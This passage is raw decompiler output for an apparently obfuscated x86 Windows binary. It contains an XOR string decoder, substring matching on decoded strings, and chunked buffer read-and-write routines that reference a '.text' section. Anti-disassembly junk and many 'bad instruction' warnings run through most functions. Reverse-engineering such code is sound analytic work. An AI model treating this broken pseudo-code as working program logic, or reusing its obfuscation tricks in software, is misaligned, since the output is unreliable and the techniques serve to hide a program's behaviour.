    param_2[iVar1] = (param_1[iVar1] ^ param_1[local_8]) + 1;
    local_8 = iVar1;
  }
  param_2[local_8] = 0;
  return param_2;
}



undefined1 * __cdecl FUN_0041b4a6(char *param_1)

{
  size_t sVar1;
  undefined1 *puVar2;
  
  sVar1 = _strlen(param_1);
  puVar2 = (undefined1 *)FUN_0040f650(sVar1 + 1);
  if (puVar2 != (undefined1 *)0x0) {
    FUN_0041b446(param_1,puVar2);
  }
  return puVar2;
}



char * __cdecl FUN_0041b4e2(char *param_1,char *param_2)

{
  char *_SubStr;
  undefined4 local_c;
  
  _SubStr = FUN_0041b3c0(param_2);
  if (_SubStr == (char *)0x0) {
    local_c = (char *)0x0;
  }
  else {
    local_c = _strstr(param_1,_SubStr);
    FUN_0040f5e0(_SubStr);
  }
  return local_c;
}



uint __cdecl FUN_0041b52c(byte *param_1,char *param_2)

{
  byte *pbVar1;
  uint uVar2;
  uint uVar3;
  byte *local_14;
  byte *local_10;
  byte *local_c;
  
  pbVar1 = FUN_0041b3c0(param_2);
  if (pbVar1 == (byte *)0x0) {
    local_c = (byte *)0x0;
  }
  else {
    for (local_c = param_1; *local_c != 0; local_c = local_c + 1) {
      local_10 = local_c;
      for (local_14 = pbVar1; *local_14 != 0; local_14 = local_14 + 1) {
        uVar2 = FUN_00411280((uint)*local_14);
        uVar3 = FUN_00411280((uint)*local_10);
        if (uVar2 != uVar3) break;
        local_10 = local_10 + 1;
      }
      if (*local_14 == 0) break;
    }
    local_c = (byte *)(-(uint)(*local_c != 0) & (uint)local_c);
    FUN_0040f5e0(pbVar1);
  }
  return (uint)local_c;
}



// WARNING: Instruction at (ram,0x0041b6a3) overlaps instruction at (ram,0x0041b6a2)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041b627)
// WARNING: Removing unreachable block (ram,0x0041b6f5)
// WARNING: Removing unreachable block (ram,0x0041b6fd)
// WARNING: Removing unreachable block (ram,0x0041b67d)
// WARNING: Removing unreachable block (ram,0x0041b64c)
// WARNING: Removing unreachable block (ram,0x0041b64f)
// WARNING: Removing unreachable block (ram,0x0041b697)
// WARNING: Removing unreachable block (ram,0x0041b6a5)
// WARNING: Removing unreachable block (ram,0x0041b674)
// WARNING: Removing unreachable block (ram,0x0041b722)
// WARNING: Removing unreachable block (ram,0x0041b67a)
// WARNING: Removing unreachable block (ram,0x0041b725)
// WARNING: Removing unreachable block (ram,0x0041b6a2)

undefined4 * __cdecl
FUN_0041b600(undefined4 param_1,undefined4 param_2,int param_3,int param_4,undefined4 *param_5)

{
  undefined4 *puVar1;
  uint uVar2;
  undefined4 *local_18;
  int local_14;
  undefined4 *local_10;
  int local_c;
  undefined4 *local_8;
  
  local_10 = param_5;
  puVar1 = (undefined4 *)((int)param_5 + param_4 + -1);
  local_8 = puVar1;
  while( true ) {
    if (local_8 <= local_10) {
      return puVar1;
    }
    local_18 = local_8;
    uVar2 = FUN_0040bc80((char *)&param_1,(uint *)&local_10,(uint *)&local_18,3,1);
    if ((uVar2 & 0xffff) == 0) break;
    local_14 = (int)local_10 - (int)param_5;
    local_c = (int)local_18 + (1 - (int)local_10);
    while (local_c != 0) {
      *(undefined1 *)(param_3 + local_14) = (undefined1)local_14;
      local_14 = local_14 + 1;
      local_c = local_c + -1;
    }
    local_10 = (undefined4 *)((int)local_18 + 1);
    puVar1 = (undefined4 *)0xffffffff;
    local_c = 0xffffffff;
  }
  return (undefined4 *)0x0;
}



// WARNING: Instruction at (ram,0x0041bbc8) overlaps instruction at (ram,0x0041bbc7)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041b9dc)
// WARNING: Removing unreachable block (ram,0x0041b83a)
// WARNING: Removing unreachable block (ram,0x0041b9d4)
// WARNING: Removing unreachable block (ram,0x0041bb30)
// WARNING: Removing unreachable block (ram,0x0041bbca)
// WARNING: Removing unreachable block (ram,0x0041bbfa)
// WARNING: Removing unreachable block (ram,0x0041ba33)
// WARNING: Removing unreachable block (ram,0x0041bac0)
// WARNING: Removing unreachable block (ram,0x0041ba01)
// WARNING: Removing unreachable block (ram,0x0041b97c)
// WARNING: Removing unreachable block (ram,0x0041b899)
// WARNING: Removing unreachable block (ram,0x0041b842)
// WARNING: Removing unreachable block (ram,0x0041b7e2)
// WARNING: Removing unreachable block (ram,0x0041b7c8)
// WARNING: Removing unreachable block (ram,0x0041b7f0)
// WARNING: Removing unreachable block (ram,0x0041b871)
// WARNING: Removing unreachable block (ram,0x0041b962)
// WARNING: Removing unreachable block (ram,0x0041b98a)
// WARNING: Removing unreachable block (ram,0x0041ba19)
// WARNING: Removing unreachable block (ram,0x0041bb75)
// WARNING: Removing unreachable block (ram,0x0041bbbc)
// WARNING: Removing unreachable block (ram,0x0041baf5)
// WARNING: Removing unreachable block (ram,0x0041bacd)
// WARNING: Removing unreachable block (ram,0x0041bc1f)
// WARNING: Removing unreachable block (ram,0x0041ba41)
// WARNING: Removing unreachable block (ram,0x0041b87f)
// WARNING: Removing unreachable block (ram,0x0041b867)
// WARNING: Removing unreachable block (ram,0x0041ba04)
// WARNING: Removing unreachable block (ram,0x0041bae7)
// WARNING: Removing unreachable block (ram,0x0041bb38)
// WARNING: Heritage AFTER dead removal. Example location: s0xffffffec : 0x0041b819
// WARNING: Removing unreachable block (ram,0x0041ba10)
// WARNING: Removing unreachable block (ram,0x0041ba0b)
// WARNING: Removing unreachable block (ram,0x0041b8a7)
// WARNING: Removing unreachable block (ram,0x0041b86a)
// WARNING: Removing unreachable block (ram,0x0041bb5d)
// WARNING: Removing unreachable block (ram,0x0041bc22)
// WARNING: Removing unreachable block (ram,0x0041ba68)
// WARNING: Removing unreachable block (ram,0x0041b876)
// WARNING: Removing unreachable block (ram,0x0041ba16)
// WARNING: Removing unreachable block (ram,0x0041bb60)
// WARNING: Removing unreachable block (ram,0x0041bb67)
// WARNING: Removing unreachable block (ram,0x0041ba90)
// WARNING: Removing unreachable block (ram,0x0041ba3e)
// WARNING: Removing unreachable block (ram,0x0041b87c)
// WARNING: Removing unreachable block (ram,0x0041b8ce)
// WARNING: Removing unreachable block (ram,0x0041ba8d)
// WARNING: Removing unreachable block (ram,0x0041bb6c)
// WARNING: Removing unreachable block (ram,0x0041bac4)
// WARNING: Removing unreachable block (ram,0x0041b8f6)
// WARNING: Removing unreachable block (ram,0x0041b8a4)
// WARNING: Removing unreachable block (ram,0x0041bb72)
// WARNING: Removing unreachable block (ram,0x0041b8f3)
// WARNING: Removing unreachable block (ram,0x0041baca)
// WARNING: Removing unreachable block (ram,0x0041baf2)
// WARNING: Restarted to delay deadcode elimination for space: stack

void __fastcall FUN_0041b7ad(undefined4 param_1,int param_2)

{
  byte *pbVar1;
  bool bVar2;
  char *in_EAX;
  undefined3 extraout_var;
  DWORD DVar4;
  undefined3 extraout_var_00;
  byte bVar6;
  int extraout_EDX;
  int iVar5;
  bool bVar7;
  undefined8 uVar8;
  byte *in_stack_0000000c;
  byte *in_stack_00000010;
  undefined1 auStackY_50 [8];
  undefined4 uStackY_48;
  uint local_20;
  uint local_1c;
  uint local_18;
  DWORD local_14;
  undefined4 local_10;
  undefined4 local_c;
  uint local_8;
  char *pcVar3;
  
  bVar2 = false;
  if (&stack0xfffffffc < (undefined1 *)0x1c) goto LAB_0041b7bf_1;
  while (bVar7 = false, bVar2) {
    *in_EAX = *in_EAX + (char)in_EAX;
    pbVar1 = (byte *)(param_2 + 1);
    bVar6 = (byte)((uint)param_2 >> 8);
    bVar2 = CARRY1(*pbVar1,bVar6);
    *pbVar1 = *pbVar1 + bVar6;
  }
  while (!bVar7) {
LAB_0041b7bf_1:
    bVar7 = true;
  }
  if (bVar7) goto LAB_0041b7e7_1;
  bVar2 = false;
  while (!bVar2) {
LAB_0041b7e7_1:
    bVar2 = true;
  }
  while( true ) {
    uStackY_48 = 0x41b828;
    uVar8 = FUN_0041ab50((undefined4 *)&stack0x00000004,1,local_14,&local_10,&local_18,&local_20);
    iVar5 = (int)((ulonglong)uVar8 >> 0x20);
    DVar4 = (DWORD)uVar8;
    pcVar3 = (char *)0x0;
    if (DVar4 == 0) break;
    bVar2 = FUN_0041ae50((undefined4 *)&stack0x00000004,DVar4,in_stack_00000010);
    pcVar3 = (char *)CONCAT31(extraout_var,bVar2);
    iVar5 = extraout_EDX;
    if (pcVar3 != (char *)0x0) break;
    local_14 = DVar4 + 0x28;
  }
  bVar2 = false;
  local_14 = 0;
  while (bVar7 = false, bVar2) {
    *pcVar3 = *pcVar3 + (char)pcVar3;
    pbVar1 = (byte *)(iVar5 + 1);
    bVar6 = (byte)((uint)iVar5 >> 8);
    bVar2 = CARRY1(*pbVar1,bVar6);
    *pbVar1 = *pbVar1 + bVar6;
  }
  while (!bVar7) {
    bVar7 = true;
  }
  if (bVar7) goto LAB_0041b981_1;
  bVar2 = false;
  while (!bVar2) {
LAB_0041b981_1:
    bVar2 = true;
  }
  while( true ) {
    uStackY_48 = 0x41b9c2;
    DVar4 = FUN_0041ab50((undefined4 *)&stack0x00000004,1,local_14,&local_c,&local_1c,&local_8);
    if (DVar4 == 0) break;
    bVar2 = FUN_0041ae50((undefined4 *)&stack0x00000004,DVar4,in_stack_0000000c);
    if (CONCAT31(extraout_var_00,bVar2) != 0) {
      FUN_0041bc38();
      if ((undefined1 *)0xffffffdb < auStackY_50) goto LAB_0041bbc1_1;
      bVar2 = false;
      while (!bVar2) {
LAB_0041bbc1_1:
        bVar2 = true;
      }
    }
    local_14 = DVar4 + 0x28;
  }
  return;
}



// WARNING: Instruction at (ram,0x0041c272) overlaps instruction at (ram,0x0041c271)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041c2ae)
// WARNING: Removing unreachable block (ram,0x0041be97)
// WARNING: Removing unreachable block (ram,0x0041bd65)
// WARNING: Removing unreachable block (ram,0x0041c039)
// WARNING: Removing unreachable block (ram,0x0041c169)
// WARNING: Removing unreachable block (ram,0x0041bd71)
// WARNING: Removing unreachable block (ram,0x0041bd6c)
// WARNING: Removing unreachable block (ram,0x0041c0c3)
// WARNING: Removing unreachable block (ram,0x0041c23e)
// WARNING: Removing unreachable block (ram,0x0041bf05)
// WARNING: Removing unreachable block (ram,0x0041c171)
// WARNING: Removing unreachable block (ram,0x0041bf83)
// WARNING: Removing unreachable block (ram,0x0041be06)
// WARNING: Removing unreachable block (ram,0x0041bd62)
// WARNING: Removing unreachable block (ram,0x0041bcae)
// WARNING: Removing unreachable block (ram,0x0041bd02)
// WARNING: Removing unreachable block (ram,0x0041bcd7)
// WARNING: Removing unreachable block (ram,0x0041bcdc)
// WARNING: Removing unreachable block (ram,0x0041bd36)
// WARNING: Removing unreachable block (ram,0x0041bd0a)
// WARNING: Removing unreachable block (ram,0x0041bd7a)
// WARNING: Removing unreachable block (ram,0x0041bf2d)
// WARNING: Removing unreachable block (ram,0x0041c0d1)
// WARNING: Removing unreachable block (ram,0x0041c2b6)
// WARNING: Removing unreachable block (ram,0x0041c097)
// WARNING: Removing unreachable block (ram,0x0041bf1f)
// WARNING: Removing unreachable block (ram,0x0041bdf8)
// WARNING: Removing unreachable block (ram,0x0041c1c0)
// WARNING: Removing unreachable block (ram,0x0041bd77)
// WARNING: Removing unreachable block (ram,0x0041bf91)
// WARNING: Removing unreachable block (ram,0x0041bfab)
// WARNING: Heritage AFTER dead removal. Example location: s0x00000010 : 0x0041c141
// WARNING: Removing unreachable block (ram,0x0041c089)
// WARNING: Removing unreachable block (ram,0x0041c198)
// WARNING: Removing unreachable block (ram,0x0041bf54)
// WARNING: Removing unreachable block (ram,0x0041bd29)
// WARNING: Removing unreachable block (ram,0x0041be2d)
// WARNING: Removing unreachable block (ram,0x0041bfb9)
// WARNING: Removing unreachable block (ram,0x0041c24c)
// WARNING: Removing unreachable block (ram,0x0041c18a)
// WARNING: Removing unreachable block (ram,0x0041bf7c)
// WARNING: Removing unreachable block (ram,0x0041bf79)
// WARNING: Removing unreachable block (ram,0x0041c1e7)
// WARNING: Removing unreachable block (ram,0x0041c266)
// WARNING: Removing unreachable block (ram,0x0041c20c)
// WARNING: Removing unreachable block (ram,0x0041bf88)
// WARNING: Removing unreachable block (ram,0x0041bfe0)
// WARNING: Removing unreachable block (ram,0x0041bf8e)
// WARNING: Removing unreachable block (ram,0x0041c20f)
// WARNING: Removing unreachable block (ram,0x0041bfb6)
// WARNING: Removing unreachable block (ram,0x0041c243)
// WARNING: Removing unreachable block (ram,0x0041c249)
// WARNING: Removing unreachable block (ram,0x0041c271)
// WARNING: Removing unreachable block (ram,0x0041c274)
// WARNING: Restarted to delay deadcode elimination for space: stack

void FUN_0041bc38(void)

{
  byte *pbVar1;
  code *pcVar2;
  uint uVar3;
  DWORD DVar4;
  DWORD extraout_ECX;
  DWORD DVar5;
  byte *pbVar6;
  short unaff_DI;
  undefined2 in_SS;
  undefined1 in_CF;
  bool bVar7;
  bool bVar8;
  undefined4 in_stack_00000004;
  undefined4 in_stack_00000008;
  uint in_stack_00000010;
  DWORD in_stack_00000014;
  uint in_stack_0000001c;
  byte *in_stack_00000020;
  uint in_stack_00000024;
  uint local_2028;
  uint local_2024;
  short local_2020;
  undefined4 local_201c [1024];
  uint local_101c;
  uint local_1018;
  byte *local_1014;
  uint local_1010;
  DWORD local_100c;
  undefined4 local_1008 [1011];
  undefined4 uStackY_3c;
  undefined4 uStackY_34;
  
  FUN_0040ff40();
  bVar8 = false;
  if ((bool)in_CF) goto LAB_0041bca5_1;
  while (bVar7 = false, bVar8) {
    bVar8 = CARRY1(*in_stack_00000020,(byte)in_stack_00000020);
    *in_stack_00000020 = *in_stack_00000020 + (byte)in_stack_00000020;
  }
  while (!bVar7) {
LAB_0041bca5_1:
    bVar7 = true;
  }
  _memset(local_1008,0,0x1000);
                    // WARNING: Bad instruction - Truncating control flow here
  _memset(local_201c,0,0x1000);
  if ((undefined1 *)0xfffffff3 < &stack0xffffffe4) goto LAB_0041bcf9_1;
  bVar8 = false;
  while (!bVar8) {
LAB_0041bcf9_1:
    bVar8 = true;
  }
  while( true ) {
    if (local_2020 != 0) {
      return;
    }
    if (local_2024 < 0x1000) {
      local_2028 = local_2024;
    }
    else {
      local_2028 = 0x1000;
    }
    local_101c = local_1010;
    if (local_2028 <= local_1010) break;
    do {
      bVar8 = true;
code_r0x0041bdff:
    } while (!bVar8);
    local_1018 = local_2028;
    FUN_0040c180(&stack0x00000004,local_100c,local_2028,local_1008);
    FUN_0040c180(&stack0x00000004,(DWORD)local_1014,local_101c,local_201c);
    bVar8 = (in_stack_00000024 & 0xffff) == 0;
    if (bVar8) {
      uStackY_34 = 0x41bef7;
      FUN_0041b600(in_stack_00000004,in_stack_00000008,(int)local_201c,local_101c,
                   (undefined4 *)local_1014);
    }
    if (bVar8 && (undefined1 *)0xffffffeb < &stack0xffffffe4) goto LAB_0041befc_1;
    bVar8 = false;
    while (!bVar8) {
LAB_0041befc_1:
      bVar8 = true;
    }
    if (bVar8) goto LAB_0041bf24_1;
    bVar8 = false;
    while (!bVar8) {
LAB_0041bf24_1:
      bVar8 = true;
    }
    uStackY_34 = in_stack_00000008;
    uStackY_3c = 0x41c018;
    FUN_0041c2ec((uint)local_1008,in_stack_00000008);
    FUN_0040c370(&stack0x00000004,local_100c,local_1018,local_1008);
    if ((undefined1 *)0xffffffef < &stack0xffffffd4) goto LAB_0041c08e_1;
    bVar8 = false;
    while (!bVar8) {
LAB_0041c08e_1:
      bVar8 = true;
    }
    bVar8 = local_2024 < local_1018;
    local_2024 = local_2024 - local_1018;
                    // WARNING: Bad instruction - Truncating control flow here
    if (bVar8) goto LAB_0041c0c8_1;
    bVar8 = false;
    while (!bVar8) {
LAB_0041c0c8_1:
      bVar8 = true;
    }
    uVar3 = local_1010 - local_101c;
    DVar4 = local_100c + local_1018;
    pbVar6 = local_1014 + local_101c;
    DVar5 = DVar4;
    if (CARRY4((uint)local_1014,local_101c) && !CARRY4((uint)local_1014,local_101c)) {
      pcVar2 = (code *)swi(0x20);
      (*pcVar2)();
      DVar5 = extraout_ECX;
    }
    local_100c = DVar4;
    if (local_2024 == 0) {
      local_2024 = in_stack_00000010;
      local_100c = in_stack_00000014;
      local_2020 = 1;
      DVar5 = in_stack_00000014;
    }
    bVar8 = false;
    while (!bVar8) {
      bVar8 = true;
    }
    bVar7 = false;
    if (bVar8) goto LAB_0041c1b7_1;
    while (bVar8 = false, bVar7) {
      pbVar1 = (byte *)segment(in_SS,(short)&stack0xfffffffc + unaff_DI + 0x172);
      bVar7 = CARRY1(*pbVar1,(byte)DVar5);
      *pbVar1 = *pbVar1 + (byte)DVar5;
    }
    while (!bVar8) {
LAB_0041c1b7_1:
      bVar8 = true;
    }
    local_1014 = pbVar6;
    local_1010 = uVar3;
    if (uVar3 == 0) {
      local_1010 = in_stack_0000001c;
      local_1014 = in_stack_00000020;
    }
  }
  bVar8 = false;
  local_101c = local_2028;
  goto code_r0x0041bdff;
}



// WARNING: Instruction at (ram,0x0041c9be) overlaps instruction at (ram,0x0041c9bd)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041c578)
// WARNING: Removing unreachable block (ram,0x0041c2ff)
// WARNING: Removing unreachable block (ram,0x0041c676)
// WARNING: Removing unreachable block (ram,0x0041c6aa)
// WARNING: Removing unreachable block (ram,0x0041c6a5)
// WARNING: Removing unreachable block (ram,0x0041c998)
// WARNING: Removing unreachable block (ram,0x0041cd95)
// WARNING: Removing unreachable block (ram,0x0041ccfb)
// WARNING: Removing unreachable block (ram,0x0041ccd3)
// WARNING: Removing unreachable block (ram,0x0041cc46)
// WARNING: Removing unreachable block (ram,0x0041cc1e)
// WARNING: Removing unreachable block (ram,0x0041cb92)
// WARNING: Removing unreachable block (ram,0x0041cb14)
// WARNING: Removing unreachable block (ram,0x0041caec)
// WARNING: Removing unreachable block (ram,0x0041ca60)
// WARNING: Removing unreachable block (ram,0x0041ca38)
// WARNING: Removing unreachable block (ram,0x0041c6b3)
// WARNING: Removing unreachable block (ram,0x0041c5f3)
// WARNING: Removing unreachable block (ram,0x0041c832)
// WARNING: Removing unreachable block (ram,0x0041c6b0)
// WARNING: Removing unreachable block (ram,0x0041c5e5)
// WARNING: Removing unreachable block (ram,0x0041c521)
// WARNING: Removing unreachable block (ram,0x0041c529)
// WARNING: Removing unreachable block (ram,0x0041c4f6)
// WARNING: Removing unreachable block (ram,0x0041c46e)
// WARNING: Removing unreachable block (ram,0x0041c446)
// WARNING: Removing unreachable block (ram,0x0041c3e2)
// WARNING: Removing unreachable block (ram,0x0041c3ba)
// WARNING: Removing unreachable block (ram,0x0041c32e)
// WARNING: Removing unreachable block (ram,0x0041c314)
// WARNING: Removing unreachable block (ram,0x0041c30b)
// WARNING: Removing unreachable block (ram,0x0041c306)
// WARNING: Removing unreachable block (ram,0x0041c311)
// WARNING: Removing unreachable block (ram,0x0041c33c)
// WARNING: Removing unreachable block (ram,0x0041c3c8)
// WARNING: Removing unreachable block (ram,0x0041c3f0)
// WARNING: Removing unreachable block (ram,0x0041c454)
// WARNING: Removing unreachable block (ram,0x0041c45c)
// WARNING: Removing unreachable block (ram,0x0041c429)
// WARNING: Removing unreachable block (ram,0x0041c47c)
// WARNING: Removing unreachable block (ram,0x0041c586)
// WARNING: Removing unreachable block (ram,0x0041c61b)
// WARNING: Removing unreachable block (ram,0x0041c746)
// WARNING: Removing unreachable block (ram,0x0041c90c)
// WARNING: Removing unreachable block (ram,0x0041c7a6)
// WARNING: Removing unreachable block (ram,0x0041c98a)
// WARNING: Removing unreachable block (ram,0x0041c74d)
// WARNING: Removing unreachable block (ram,0x0041c60d)
// WARNING: Removing unreachable block (ram,0x0041ca2a)
// WARNING: Removing unreachable block (ram,0x0041ca52)
// WARNING: Removing unreachable block (ram,0x0041cade)
// WARNING: Removing unreachable block (ram,0x0041cb06)
// WARNING: Removing unreachable block (ram,0x0041cb78)
// WARNING: Removing unreachable block (ram,0x0041cba0)
// WARNING: Removing unreachable block (ram,0x0041cba8)
// WARNING: Removing unreachable block (ram,0x0041cc2c)
// WARNING: Removing unreachable block (ram,0x0041cce1)
// WARNING: Removing unreachable block (ram,0x0041cd09)
// WARNING: Removing unreachable block (ram,0x0041cc54)
// WARNING: Removing unreachable block (ram,0x0041c8be)
// WARNING: Removing unreachable block (ram,0x0041c8c4)
// WARNING: Removing unreachable block (ram,0x0041cb6a)
// WARNING: Removing unreachable block (ram,0x0041c6db)
// WARNING: Removing unreachable block (ram,0x0041c513)
// WARNING: Removing unreachable block (ram,0x0041c333)
// WARNING: Removing unreachable block (ram,0x0041c6d2)
// WARNING: Removing unreachable block (ram,0x0041c6cd)
// WARNING: Removing unreachable block (ram,0x0041c9b2)
// WARNING: Removing unreachable block (ram,0x0041cc7b)
// WARNING: Removing unreachable block (ram,0x0041cb3b)
// WARNING: Removing unreachable block (ram,0x0041ca23)
// WARNING: Removing unreachable block (ram,0x0041c9c0)
// WARNING: Removing unreachable block (ram,0x0041c933)
// WARNING: Removing unreachable block (ram,0x0041c7cd)
// WARNING: Removing unreachable block (ram,0x0041c417)
// WARNING: Removing unreachable block (ram,0x0041c339)
// WARNING: Removing unreachable block (ram,0x0041c363)
// WARNING: Removing unreachable block (ram,0x0041c642)
// WARNING: Removing unreachable block (ram,0x0041c6d8)
// WARNING: Removing unreachable block (ram,0x0041ca1b)
// WARNING: Removing unreachable block (ram,0x0041ca87)
// WARNING: Removing unreachable block (ram,0x0041cd30)
// WARNING: Removing unreachable block (ram,0x0041cd55)
// WARNING: Removing unreachable block (ram,0x0041cb60)
// WARNING: Removing unreachable block (ram,0x0041caac)
// WARNING: Removing unreachable block (ram,0x0041c752)
// WARNING: Removing unreachable block (ram,0x0041c958)
// WARNING: Removing unreachable block (ram,0x0041c702)
// WARNING: Removing unreachable block (ram,0x0041c84c)
// WARNING: Removing unreachable block (ram,0x0041c43f)
// WARNING: Removing unreachable block (ram,0x0041c38b)
// WARNING: Removing unreachable block (ram,0x0041c388)
// WARNING: Removing unreachable block (ram,0x0041c43c)
// WARNING: Removing unreachable block (ram,0x0041c6ff)
// WARNING: Removing unreachable block (ram,0x0041c95b)
// WARNING: Removing unreachable block (ram,0x0041c7f2)
// WARNING: Removing unreachable block (ram,0x0041ca2f)
// WARNING: Removing unreachable block (ram,0x0041caaf)
// WARNING: Removing unreachable block (ram,0x0041cb63)
// WARNING: Removing unreachable block (ram,0x0041cd58)
// WARNING: Removing unreachable block (ram,0x0041cd8c)
// WARNING: Removing unreachable block (ram,0x0041cd87)
// WARNING: Removing unreachable block (ram,0x0041ca35)
// WARNING: Removing unreachable block (ram,0x0041c758)
// WARNING: Removing unreachable block (ram,0x0041c3bf)
// WARNING: Removing unreachable block (ram,0x0041c44b)
// WARNING: Removing unreachable block (ram,0x0041c98f)
// WARNING: Removing unreachable block (ram,0x0041c75b)
// WARNING: Removing unreachable block (ram,0x0041cae3)
// WARNING: Removing unreachable block (ram,0x0041cb6f)
// WARNING: Removing unreachable block (ram,0x0041cb75)
// WARNING: Removing unreachable block (ram,0x0041cae9)
// WARNING: Removing unreachable block (ram,0x0041ca5d)
// WARNING: Removing unreachable block (ram,0x0041c7f5)
// WARNING: Removing unreachable block (ram,0x0041c451)
// WARNING: Removing unreachable block (ram,0x0041c3c5)
// WARNING: Removing unreachable block (ram,0x0041cd92)
// WARNING: Removing unreachable block (ram,0x0041c829)
// WARNING: Removing unreachable block (ram,0x0041c824)
// WARNING: Removing unreachable block (ram,0x0041cbc7)
// WARNING: Removing unreachable block (ram,0x0041c479)
// WARNING: Removing unreachable block (ram,0x0041c3ed)
// WARNING: Removing unreachable block (ram,0x0041c4b3)
// WARNING: Removing unreachable block (ram,0x0041c4b6)
// WARNING: Removing unreachable block (ram,0x0041c995)
// WARNING: Removing unreachable block (ram,0x0041cb11)
// WARNING: Removing unreachable block (ram,0x0041cb9d)
// WARNING: Removing unreachable block (ram,0x0041c85a)
// WARNING: Removing unreachable block (ram,0x0041cbec)
// WARNING: Removing unreachable block (ram,0x0041c4e4)
// WARNING: Removing unreachable block (ram,0x0041c4e1)
// WARNING: Removing unreachable block (ram,0x0041c82f)
// WARNING: Removing unreachable block (ram,0x0041cbef)
// WARNING: Removing unreachable block (ram,0x0041c857)
// WARNING: Removing unreachable block (ram,0x0041c518)
// WARNING: Removing unreachable block (ram,0x0041cc23)
// WARNING: Removing unreachable block (ram,0x0041c881)
// WARNING: Removing unreachable block (ram,0x0041c51e)
// WARNING: Removing unreachable block (ram,0x0041cc29)
// WARNING: Removing unreachable block (ram,0x0041c8a6)
// WARNING: Removing unreachable block (ram,0x0041cc51)
// WARNING: Removing unreachable block (ram,0x0041c8a9)
// WARNING: Removing unreachable block (ram,0x0041c8b5)
// WARNING: Removing unreachable block (ram,0x0041c8b0)
// WARNING: Removing unreachable block (ram,0x0041c8bb)
// WARNING: Removing unreachable block (ram,0x0041c9bd)

ulonglong __fastcall FUN_0041c2ec(uint param_1,undefined4 param_2)

{
  code *pcVar1;
  uint uVar2;
  byte *pbVar3;
  uint uVar4;
  undefined1 *puVar5;
  uint extraout_ECX;
  uint uVar6;
  uint extraout_ECX_00;
  byte bVar7;
  uint extraout_EDX;
  int extraout_EDX_00;
  undefined4 extraout_EDX_01;
  bool bVar8;
  undefined1 uVar9;
  bool bVar10;
  ulonglong uVar11;
  int in_stack_00000004;
  undefined4 in_stack_00000008;
  int in_stack_00000010;
  uint in_stack_00000014;
  uint in_stack_0000001c;
  uint local_1c;
  int local_18;
  uint local_14;
  uint local_10;
  uint local_c;
  uint local_8;
  
  uVar6 = (in_stack_00000014 - 1) + in_stack_00000010;
  local_10 = in_stack_00000014;
  local_1c = uVar6;
  local_8 = uVar6;
  while (uVar4 = local_10, local_10 < local_1c) {
    uVar2 = FUN_0040bc80((char *)&stack0x00000004,&local_10,&local_1c,4,
                         (ushort)((in_stack_0000001c & 0xffff) == 0));
    bVar8 = false;
    uVar6 = extraout_ECX;
    uVar4 = extraout_EDX;
    if ((uVar2 & 0xffff) == 0) break;
    while (!bVar8) {
      bVar8 = true;
    }
    bVar8 = local_10 < in_stack_00000014;
    local_18 = local_10 - in_stack_00000014;
    uVar9 = !bVar8 || bVar8;
    if (bVar8 && !bVar8) {
      pcVar1 = (code *)swi(0x20);
      (*pcVar1)();
    }
    if (!(bool)uVar9) {
      uVar9 = true;
    }
    if (!(bool)uVar9) {
      pcVar1 = (code *)swi(0x20);
      (*pcVar1)();
    }
    if ((bool)uVar9) goto LAB_0041c5ea_1;
    bVar8 = false;
    while (!bVar8) {
LAB_0041c5ea_1:
      bVar8 = true;
    }
    if (bVar8) goto LAB_0041c612_1;
    bVar8 = false;
    while (!bVar8) {
LAB_0041c612_1:
      bVar8 = true;
    }
    local_c = (local_1c - local_10) + 1;
    FUN_0041cdb9();
    FUN_0041d444();
    if ((undefined1 *)0xffffffeb < &stack0xffffffc4) goto LAB_0041c79d_1;
    bVar8 = false;
    while (!bVar8) {
LAB_0041c79d_1:
      bVar8 = true;
    }
                    // WARNING: Bad instruction - Truncating control flow here
    FUN_0040dd3f(in_stack_00000008,in_stack_00000004,in_stack_00000004,in_stack_00000008,
                 s__text_004295b8,&local_14);
    bVar10 = CARRY4(DAT_0042d4d8,local_14);
    DAT_0042d4d8 = DAT_0042d4d8 + local_14;
    bVar8 = false;
    if (bVar10) goto LAB_0041c903_1;
    while (bVar10 = false, bVar8) {
      pbVar3 = (byte *)(extraout_EDX_00 + 1);
      bVar7 = (byte)((uint)extraout_EDX_00 >> 8);
      bVar8 = CARRY1(*pbVar3,bVar7);
      *pbVar3 = *pbVar3 + bVar7;
    }
    while (!bVar10) {
LAB_0041c903_1:
      bVar10 = true;
    }
    bVar8 = CARRY4(local_10,local_c);
    uVar6 = local_10 + local_c;
    local_1c = local_8;
    local_10 = uVar6;
    if (bVar8 && !bVar8) {
      pcVar1 = (code *)swi(0x20);
      (*pcVar1)();
      uVar6 = extraout_ECX_00;
    }
  }
  pbVar3 = FUN_0041f395(uVar6,uVar4);
  uVar6 = -(uint)(((uint)pbVar3 & 0xffff) != 0);
  uVar4 = uVar6 & 0x4f3;
  uVar11 = CONCAT44(extraout_EDX_01,uVar6) & 0xffffffff000004f3;
  bVar8 = CARRY4(DAT_0042d4d8,uVar4);
  DAT_0042d4d8 = DAT_0042d4d8 + uVar4;
  uVar9 = !bVar8 || bVar8;
  if (bVar8 && !bVar8) {
    pcVar1 = (code *)swi(0x20);
    uVar11 = (*pcVar1)();
  }
  puVar5 = (undefined1 *)uVar11;
  if ((bool)uVar9) goto LAB_0041ccd8_1;
  bVar8 = false;
  while (!bVar8) {
LAB_0041ccd8_1:
    bVar8 = true;
  }
  if (bVar8) goto LAB_0041cd00_1;
  puVar5 = &DAT_90870972;
  bVar8 = false;
  while (!bVar8) {
LAB_0041cd00_1:
    bVar8 = true;
  }
  if (!bVar8) {
    puVar5 = &DAT_90870972;
  }
  return CONCAT44((int)(uVar11 >> 0x20),puVar5);
}



// WARNING: Instruction at (ram,0x0041d039) overlaps instruction at (ram,0x0041d038)
// 
// WARNING: Control flow encountered bad instruction data
// WARNING: Removing unreachable block (ram,0x0041d29e)
// WARNING: Removing unreachable block (ram,0x0041cff6)
// WARNING: Removing unreachable block (ram,0x0041d2a6)
// WARNING: Removing unreachable block (ram,0x0041d2e9)
// WARNING: Removing unreachable block (ram,0x0041d24a)
// WARNING: Removing unreachable block (ram,0x0041d222)
// WARNING: Removing unreachable block (ram,0x0041d188)
// WARNING: Removing unreachable block (ram,0x0041d160)
// WARNING: Removing unreachable block (ram,0x0041d0fc)
// WARNING: Removing unreachable block (ram,0x0041d0d4)
